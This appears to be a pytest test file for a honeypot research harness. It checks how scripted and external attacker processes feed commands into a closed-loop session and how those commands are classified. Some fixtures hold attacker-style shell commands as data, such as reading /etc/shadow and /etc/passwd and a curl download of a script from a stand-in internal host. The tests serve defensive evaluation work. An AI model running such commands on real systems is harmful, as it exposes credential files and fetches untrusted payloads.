"""Task 4.14 — tests for the attacker protocol.

The protocol is a boundary between this project and Project 3, so the tests are mostly about
the *contract*: that the reference attacker reproduces the old cycling exactly, that a foreign
attacker is actually consulted, and that a misbehaving far side raises rather than silently
returning "no command" (which would look like the attacker choosing to leave).
"""

from __future__ import annotations

import json
import sys
from dataclasses import dataclass, field

import pytest

from gnsr.eval.attacker import (
    AttackerError,
    AttackerModel,
    ScriptedAttacker,
    StdioAttacker,
    command_row,
)
from gnsr.eval.closed_loop import (
    ControllerResponse,
    HoneypotController,
    SessionState,
    run_session,
)
from gnsr.granular.behavior_table import CONDITION_ATTRS


# ---------------------------------------------------------------------------
# Test doubles
# ---------------------------------------------------------------------------
@dataclass
class _Obs:
    command: str
    row: dict


@dataclass
class _Session:
    session_id: str
    technique_id: str
    observations: list = field(default_factory=list)


class _StubController(HoneypotController):
    """A controller that never classifies, so the loop can be tested in isolation.

    It records the rows it is handed, which is how the tests check that a novel attacker
    command is coarsened rather than dropped.
    """

    name = "stub"

    def __init__(self) -> None:
        super().__init__(profiles=None, kg=None, ref=None)
        self.seen: list[dict] = []

    def choose_action(self, verdict, row, truth=None):
        return "expose_system_inventory", "static"

    def respond(self, row, command, state=None, truth=None):
        self.seen.append(dict(row))
        return ControllerResponse(action="expose_system_inventory", mode="static",
                                  verdict="stub", confidence=0.5, n_candidates=0,
                                  uncertainty=0.0, top=None, survivors=0)


def _scripted_attacker(commands: list[str]) -> ScriptedAttacker:
    return ScriptedAttacker(repertoire=list(commands),
                            rows=[command_row(c) for c in commands])


# ---------------------------------------------------------------------------
# ScriptedAttacker — the reference must reproduce the old expression exactly
# ---------------------------------------------------------------------------
def test_scripted_attacker_cycles_the_repertoire() -> None:
    a = _scripted_attacker(["one", "two", "three"])
    history: list[str] = []
    got = []
    for _ in range(7):
        cmd = a.next_command(history, "", "T1000")
        got.append(cmd)
        history.append(cmd)
    assert got == ["one", "two", "three", "one", "two", "three", "one"]


def test_scripted_attacker_ignores_the_honeypots_reply() -> None:
    """A script-follower must not change what it sends when the reply changes."""
    a = _scripted_attacker(["a", "b"])
    assert a.next_command([], "completely different", "T1") == "a"
    assert a.next_command([], "anything at all", "T1") == "a"


def test_scripted_attacker_with_empty_repertoire_gives_up() -> None:
    assert ScriptedAttacker(repertoire=[]).next_command([], "", "T1") is None


def test_scripted_row_lookup_respects_cycling() -> None:
    """Turn 4 of a 2-command script is command 0, and must get command 0's stored row."""
    a = ScriptedAttacker(repertoire=["x", "y"], rows=[{"tag": "row-x"}, {"tag": "row-y"}])
    assert a.row_for("x", 0) == {"tag": "row-x"}
    assert a.row_for("y", 1) == {"tag": "row-y"}
    assert a.row_for("x", 2) == {"tag": "row-x"}
    assert a.row_for("y", 3) == {"tag": "row-y"}


def test_scripted_row_lookup_returns_none_for_a_mismatch() -> None:
    a = ScriptedAttacker(repertoire=["x"], rows=[{"tag": "row-x"}])
    assert a.row_for("something-else", 0) is None


def test_from_session_uses_the_observations_in_order() -> None:
    session = _Session("s1", "T1000", [_Obs("whoami", {"binary_family": "discovery"}),
                                       _Obs("cat /etc/passwd", {"binary_family": "file_ops"})])
    a = ScriptedAttacker.from_session(session)
    assert a.repertoire == ["whoami", "cat /etc/passwd"]
    assert a.rows[1]["binary_family"] == "file_ops"


def test_protocol_is_structural() -> None:
    """Any object with the right method satisfies the protocol — Project 3 is not a subclass."""
    class Foreign:
        def next_command(self, history, last_response, objective):
            return "ls"

    assert isinstance(_scripted_attacker(["ls"]), AttackerModel)
    assert isinstance(Foreign(), AttackerModel)
    assert not isinstance(object(), AttackerModel)


# ---------------------------------------------------------------------------
# command_row — one coarsening path for invented commands
# ---------------------------------------------------------------------------
def test_command_row_has_the_condition_attributes() -> None:
    row = command_row("cat /etc/shadow")
    for attr in CONDITION_ATTRS:
        assert attr in row, attr


def test_command_row_matches_the_live_observation_path() -> None:
    """The attacker's invented command must coarsen exactly like a live observation."""
    from gnsr.reasoning.log_parser import Observation

    cmd = "curl http://10.0.0.5/x.sh -o /tmp/x.sh"
    live = Observation(session_id="s", index=0, command=cmd).attributes()
    assert command_row(cmd) == live


# ---------------------------------------------------------------------------
# The loop actually consults the attacker
# ---------------------------------------------------------------------------
def test_loop_uses_a_foreign_attacker() -> None:
    class Fixed:
        def __init__(self, commands):
            self.commands = commands

        def next_command(self, history, last_response, objective):
            return self.commands[len(history)] if len(history) < len(self.commands) else None

    session = _Session("s1", "T1000", [_Obs("whoami", {"binary_family": "discovery"})])
    ctrl = _StubController()
    result = run_session(session, ctrl, attacker=Fixed(["whoami", "id", "ls /"]), max_turns=8)

    assert [t.command for t in result.turns] == ["whoami", "id", "ls /"]
    assert result.abandoned is True          # the attacker ran out and gave up
    assert len(ctrl.seen) == 3


def test_loop_coarsens_a_novel_command_instead_of_dropping_it() -> None:
    """A command no stored observation covers must still reach the classifier."""
    class Novel:
        def next_command(self, history, last_response, objective):
            return "uname -a" if not history else None

    session = _Session("s1", "T1000", [_Obs("whoami", {"binary_family": "discovery"})])
    ctrl = _StubController()
    result = run_session(session, ctrl, attacker=Novel(), max_turns=4)

    assert len(result.turns) == 1
    assert result.turns[0].command == "uname -a"
    assert ctrl.seen[0].get("binary_family") is not None


def test_loop_passes_the_rendered_reply_to_the_attacker() -> None:
    """With a renderer, the attacker sees real text; without one it sees nothing."""
    seen: list[str] = []

    class Recorder:
        def next_command(self, history, last_response, objective):
            seen.append(last_response)
            return "whoami" if len(history) < 2 else None

    session = _Session("s1", "T1000", [_Obs("whoami", {"binary_family": "discovery"})])
    run_session(session, _StubController(), attacker=Recorder(),
                render=lambda cmd, action: f"reply to {cmd}", max_turns=4)
    # Three calls: the recorder answers "whoami" while history has <2 entries, so it is
    # asked on turns 0, 1 and 2, and only then returns None.
    assert seen == ["", "reply to whoami", "reply to whoami"]

    seen.clear()
    run_session(session, _StubController(), attacker=Recorder(), max_turns=4)
    assert seen == ["", "", ""]      # no renderer => the scripted-style empty reply


def test_default_path_is_the_scripted_attacker() -> None:
    """No attacker passed => the session's own repertoire, cycled, as before."""
    session = _Session("s1", "T1000", [_Obs("whoami", {"binary_family": "discovery"}),
                                       _Obs("id", {"binary_family": "discovery"})])
    result = run_session(session, _StubController(), max_turns=5)
    assert [t.command for t in result.turns] == ["whoami", "id", "whoami", "id", "whoami"]


def test_empty_session_returns_immediately() -> None:
    result = run_session(_Session("s1", "T1000", []), _StubController())
    assert result.turns == []
    assert result.abandoned is False


# ---------------------------------------------------------------------------
# StdioAttacker — the wire
# ---------------------------------------------------------------------------
_ECHO_AGENT = (
    "import sys, json\n"
    "for line in sys.stdin:\n"
    "    req = json.loads(line)\n"
    # The harness asks for a per-reply FIDELITY verdict on its own message
    # (`kind: judge`, Task 5.5 split it into a separate role). A protocol peer
    # must answer it — crashing here killed the process and the NEXT turn's
    # write failed with a dead pipe.
    "    if req.get('kind') == 'judge':\n"
    "        print(json.dumps({'plausible': False}), flush=True)\n"
    "        continue\n"
    "    n = len(req['history'])\n"
    "    if n >= 2:\n"
    "        print(json.dumps({'command': None}), flush=True)\n"
    "    else:\n"
    "        print(json.dumps({'command': 'echo turn' + str(n)}), flush=True)\n"
)


def _stdio(program: str) -> StdioAttacker:
    return StdioAttacker(argv=[sys.executable, "-c", program])


def test_stdio_round_trip() -> None:
    with _stdio(_ECHO_AGENT) as agent:
        assert agent.next_command([], "", "T1") == "echo turn0"
        assert agent.next_command(["echo turn0"], "ok", "T1") == "echo turn1"
        assert agent.next_command(["a", "b"], "ok", "T1") is None
        # Turns 2 and 3 carry a previous reply, so the harness must have ASKED the
        # judge about each — the channel that once produced zero judgements.
        assert agent.plausibility == [False, False]
        # The instrument's own accounting: every ask was answered, so the
        # denominator and the verdict count agree (Task 5.6).
        assert agent.judge_asks == 2
        assert agent.judge_verdicts == 2
        assert agent.judge_none == 0
        assert agent.empty_replies == 0


def test_stdio_counts_empty_replies_without_judging() -> None:
    """An empty reply (a real host's `grep -q` is silent) is counted, not judged.

    `run_session` passes last_response="" both for turn 0 and for an empty reply;
    the `history` parameter is what separates them. Without this count the
    fidelity channel's coverage reads as judge failures when it is silent replies.
    """
    with _stdio(_ECHO_AGENT) as agent:
        agent.next_command(["a"], "", "T1")     # prior reply existed, and was empty
        assert agent.empty_replies == 1
        assert agent.judge_asks == 0            # nothing to judge -> no ask


def test_stdio_give_up_forms() -> None:
    for program in ('print(\'{"command": null}\', flush=True)',
                    'print(\'{"done": true}\', flush=True)',
                    'pass'):
        with _stdio(program) as agent:
            assert agent.next_command([], "", "T1") is None


def test_stdio_rejects_malformed_json() -> None:
    with _stdio('print("not json at all", flush=True)') as agent:
        with pytest.raises(AttackerError):
            agent.next_command([], "", "T1")


def test_stdio_rejects_a_non_string_command() -> None:
    with _stdio('print(\'{"command": 42}\', flush=True)') as agent:
        with pytest.raises(AttackerError):
            agent.next_command([], "", "T1")


def test_stdio_sends_the_documented_request_shape() -> None:
    """The far side must receive protocol version, turn, objective, history and reply."""
    program = (
        "import sys, json\n"
        "req = json.loads(sys.stdin.readline())\n"
        "print(json.dumps({'command': json.dumps(sorted(req))}), flush=True)\n"
    )
    with _stdio(program) as agent:
        echoed = agent.next_command(["a", "b"], "hello", "T1000")
    assert json.loads(echoed) == ["history", "last_response", "objective", "protocol", "turn"]
